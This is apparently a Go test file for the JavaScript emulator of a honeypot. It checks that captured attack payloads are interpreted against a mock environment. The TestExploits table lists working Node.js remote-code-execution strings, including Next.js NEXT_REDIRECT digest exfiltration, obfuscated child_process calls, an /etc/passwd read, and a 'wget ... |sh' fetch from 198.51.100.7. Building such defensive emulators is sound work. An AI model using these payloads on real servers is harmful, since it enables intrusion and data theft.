package js

import (
	"slices"
	"strings"
	"testing"
	"time"

	"github.com/the-it-dept/honeypot/internal/testkit/raced"
)

func env(ran *[]string) Env {
	return Env{Run: func(l string) (string, int) {
		*ran = append(*ran, l)
		if strings.HasPrefix(l, "false") {
			return "", 1
		}
		return "out of " + l + "\n", 0
	}, Read: func(p string) ([]byte, bool) { return []byte("root:x:0:0"), p == "/etc/passwd" }, Write: func(string, []byte) bool { return true }, Vars: map[string]string{"KEY": "k"}, Host: "node", PID: 7}
}

func TestExploits(t *testing.T) {
	for _, c := range []struct{ src, ran, digest string }{
		{"var res=process.mainModule.require('child_process').execSync('id').toString().trim();;throw Object.assign(new Error('NEXT_REDIRECT'),{digest: `NEXT_REDIRECT;push;/login?a=${res};307;`});", "id", "NEXT_REDIRECT;push;/login?a=out of id;307;"},
		{"process.mainModule.require('child_process').exec('wget -qO- http://198.51.100.7/r2|sh');", "wget -qO- http://198.51.100.7/r2|sh", ""},
		{"var res=process.mainModule.require('child_process').spawnSync('sh',['-c','id; uname']).stdout.toString();throw Object.assign(new Error('x'),{digest:`${res}`})", "sh -c 'id; uname'", "out of sh -c 'id; uname'\n"},
		{"var res = process.mainModule.require('child_process').execSync(Buffer.from('aWQ=','base64').toString(),{timeout:5000}).toString('base64'); throw {digest: res}", "id", "b3V0IG9mIGlkCg=="},
		{"let c='cur'+'l x'; const {execSync:e}=global.process.mainModule.constructor._load ? require('child_process') : require('child_process'); e(c)", "curl x", ""},
		{"(async()=>{const r=(await import('node:child_process')).execSync(atob('aWQ='));throw Object.assign(new Error('a'),{digest:encodeURIComponent(r)})})()", "id", "out%20of%20id%0A"},
		{"require('child_process').exec('id',(e,so,se)=>{throw {digest: so}})", "id", "out of id\n"},
		{"try{process.mainModule.require('child_process').execSync('false')}catch(e){throw Object.assign(new Error('z'),{digest:'failed '+e.status})}", "false", "failed 1"},
		{"var x=41*271;throw Object.assign(new Error('NEXT_REDIRECT'),{digest:`NEXT_REDIRECT;push;/login?a=${x};307;`});", "", "NEXT_REDIRECT;push;/login?a=11111;307;"},
		{"throw {digest: require('fs').readFileSync('/etc/passwd','utf8')}", "", "root:x:0:0"},
		{"eval(String.fromCharCode(114,101,113,117,105,114,101)+\"('child_process').execSync('id')\")", "id", ""},
		{"process.getBuiltinModule('child_process').spawn('bash',['-c','id'],{detached:true}).unref()", "bash -c id", ""},
	} {
		var ran []string
		_, th, why := Run(t.Context(), env(&ran), c.src)
		digest := ""
		if th != nil {
			digest = th.Digest
		}
		if why != "" || strings.Join(ran, "|") != c.ran || digest != c.digest {
			t.Errorf("%s\nran %q, digest %q, fault %q", c.src, ran, digest, why)
		}
	}
	var ran []string
	if v, _, why := Run(t.Context(), env(&ran), "function f(a){return a+1} return [f(1),'b'].join('-')"); v != "2-b" {
		t.Errorf("%q %q", v, why)
	}
}

func TestBounds(t *testing.T) {
	for _, s := range []string{strings.Repeat("(", 1e5), strings.Repeat("{", 1e5), "f=()=>f();f()", "a='x'.repeat(1e6);b=[a,a,a,a,a,a,a,a,a,a].join('')", "a='x';" + strings.Repeat("a+=a;", 200), "[1].map(eval)", "`${`${`${a}`}`}`", strings.Repeat("eval('", 3000), "a=[];a.push(a);a.join()", "a={};a.message=a;throw a", "JSON.stringify(process)", "require('child_process').exec()", "a={};a.message=[a,a,a,a,a,a,a,a];for1;throw a", "a={};a.message=[a,a,a,a,a,a,a,a];throw a"} {
		var ran []string
		at := time.Now()
		Run(t.Context(), env(&ran), s)
		if d := time.Since(at); d > raced.Limit(time.Second) {
			t.Errorf("%.30s: %v", s, d)
		}
	}
}

func FuzzRun(f *testing.F) {
	for _, s := range []string{"var a=`x${1+2}`;throw {digest:a}", "require('child_process').execFile('a',['b'],{},(e,s)=>{return s})", "try{a.b}catch(e){}finally{};if(1<2)x=3;else{y=4}", "async function f(a,b){return a?.b??[...b]};f(1,[2])", "const {a,b:c}={a:1,'b':2,...z};new Error(c).message.split('').reverse()"} {
		f.Add(s)
	}
	f.Fuzz(func(t *testing.T, s string) {
		if len(s) > 4096 {
			return
		}
		var ran []string
		Run(t.Context(), env(&ran), s)
		if slices.Contains(ran, "\x00never") {
			t.Fatal("never")
		}
	})
}
